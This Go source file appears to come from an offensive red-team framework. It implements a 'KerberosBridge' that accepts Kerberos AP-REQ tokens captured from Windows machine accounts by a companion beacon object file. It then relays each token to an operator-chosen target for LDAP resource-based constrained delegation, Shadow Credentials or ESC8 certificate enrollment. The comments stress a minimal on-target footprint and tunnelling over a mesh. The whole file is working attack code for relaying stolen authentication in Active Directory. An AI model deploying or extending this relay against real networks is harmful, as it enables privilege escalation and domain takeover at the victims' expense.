package relay

import (
	"encoding/binary"
	"fmt"
	"io"
	"net"
	"time"
)

// KerberosBridge is the mesh-facing receiving end of the KrbRelay chain. The
// Windows BOF (bof-src/krbrelay) does the Windows-only half — COM-activation
// coercion, the temporary RPC endpoint, and SSPI interception of the machine
// account's AP-REQ — then streams the captured token to this bridge over a
// local TCP port (which the operator forwards over the mesh with `--via`). The
// bridge drives a pre-configured KerberosTarget (LDAP RBCD / Shadow-Credentials,
// or ESC8 web enrollment) and reports the outcome back to the BOF.
//
// The action + real target are configured OPERATOR-side (here), not by the BOF:
// the BOF is a dumb capture-and-forward so it carries no relay logic or target
// addresses on disk (P4/P5 — minimal on-target footprint, operator-controlled
// blast radius). Each captured AP-REQ is a fresh one-shot relay, so the bridge
// asks the factory for a new KerberosTarget per connection.

// Frame magics.
var (
	krbFrameMagic  = []byte("KRB1") // BOF → bridge: captured AP-REQ
	krbStatusMagic = []byte("KRBR") // bridge → BOF: relay outcome
)

const (
	krbFrameVersion = 0x01
	krbMaxToken     = 256 << 10 // 256 KiB — an AP-REQ with a fat PAC, generously
	krbMaxSPN       = 1024
)

// KrbCapture is one AP-REQ the BOF captured, with the SPN it coerced against
// (informational — the target is operator-configured).
type KrbCapture struct {
	SPN   string
	Token []byte
}

// readKrbFrame reads one BOF capture frame off r.
func readKrbFrame(r io.Reader) (*KrbCapture, error) {
	hdr := make([]byte, 5)
	if _, err := io.ReadFull(r, hdr); err != nil {
		return nil, err
	}
	if !equalBytes(hdr[:4], krbFrameMagic) {
		return nil, fmt.Errorf("relay: bad krb frame magic %q", hdr[:4])
	}
	if hdr[4] != krbFrameVersion {
		return nil, fmt.Errorf("relay: unsupported krb frame version %d", hdr[4])
	}
	var lb [4]byte
	if _, err := io.ReadFull(r, lb[:2]); err != nil {
		return nil, err
	}
	spnLen := int(binary.BigEndian.Uint16(lb[:2]))
	if spnLen > krbMaxSPN {
		return nil, fmt.Errorf("relay: krb SPN too long (%d)", spnLen)
	}
	spn := make([]byte, spnLen)
	if _, err := io.ReadFull(r, spn); err != nil {
		return nil, err
	}
	if _, err := io.ReadFull(r, lb[:4]); err != nil {
		return nil, err
	}
	tokLen := int(binary.BigEndian.Uint32(lb[:4]))
	if tokLen == 0 || tokLen > krbMaxToken {
		return nil, fmt.Errorf("relay: krb token length out of range (%d)", tokLen)
	}
	tok := make([]byte, tokLen)
	if _, err := io.ReadFull(r, tok); err != nil {
		return nil, err
	}
	return &KrbCapture{SPN: string(spn), Token: tok}, nil
}

// writeKrbStatus writes the relay outcome back to the BOF.
func writeKrbStatus(w io.Writer, ok bool, msg string) error {
	out := append([]byte{}, krbStatusMagic...)
	if ok {
		out = append(out, 0x00)
	} else {
		out = append(out, 0x01)
	}
	if len(msg) > 0xffff {
		msg = msg[:0xffff]
	}
	var l [2]byte
	binary.BigEndian.PutUint16(l[:], uint16(len(msg)))
	out = append(out, l[0], l[1])
	out = append(out, []byte(msg)...)
	_, err := w.Write(out)
	return err
}

// KerberosBridge listens for BOF captures and relays each to a fresh target.
type KerberosBridge struct {
	ln      net.Listener
	factory func() (KerberosTarget, error)
	log     Logf
}

// NewKerberosBridge binds a bridge to ln. factory returns a fresh one-shot
// KerberosTarget for each captured AP-REQ (e.g. a new LDAPTarget with the RBCD
// action, or an ESC8Target).
func NewKerberosBridge(ln net.Listener, factory func() (KerberosTarget, error), log Logf) *KerberosBridge {
	if log == nil {
		log = func(string, ...any) {}
	}
	return &KerberosBridge{ln: ln, factory: factory, log: log}
}

// Serve accepts connections until the listener is closed. Each connection is one
// captured AP-REQ. Errors on a single capture are reported to that BOF and
// logged; they do not stop the bridge.
func (b *KerberosBridge) Serve() error {
	for {
		conn, err := b.ln.Accept()
		if err != nil {
			return err
		}
		go b.handleConn(conn)
	}
}

// Close stops the bridge.
func (b *KerberosBridge) Close() error { return b.ln.Close() }

func (b *KerberosBridge) handleConn(conn net.Conn) {
	defer conn.Close()
	_ = conn.SetDeadline(time.Now().Add(60 * time.Second))

	capt, err := readKrbFrame(conn)
	if err != nil {
		b.log("relay/krbridge: read frame: %v", err)
		return
	}
	b.log("relay/krbridge: captured AP-REQ (%d bytes) for SPN %q — relaying", len(capt.Token), capt.SPN)

	relayErr := b.relay(capt)
	if relayErr != nil {
		b.log("relay/krbridge: relay failed: %v", relayErr)
		_ = writeKrbStatus(conn, false, relayErr.Error())
		return
	}
	b.log("relay/krbridge: relay succeeded for SPN %q", capt.SPN)
	_ = writeKrbStatus(conn, true, "relayed OK")
}

func (b *KerberosBridge) relay(capt *KrbCapture) error {
	tgt, err := b.factory()
	if err != nil {
		return fmt.Errorf("target: %w", err)
	}
	defer tgt.Close()
	return tgt.RelayAPReq(capt.Token)
}
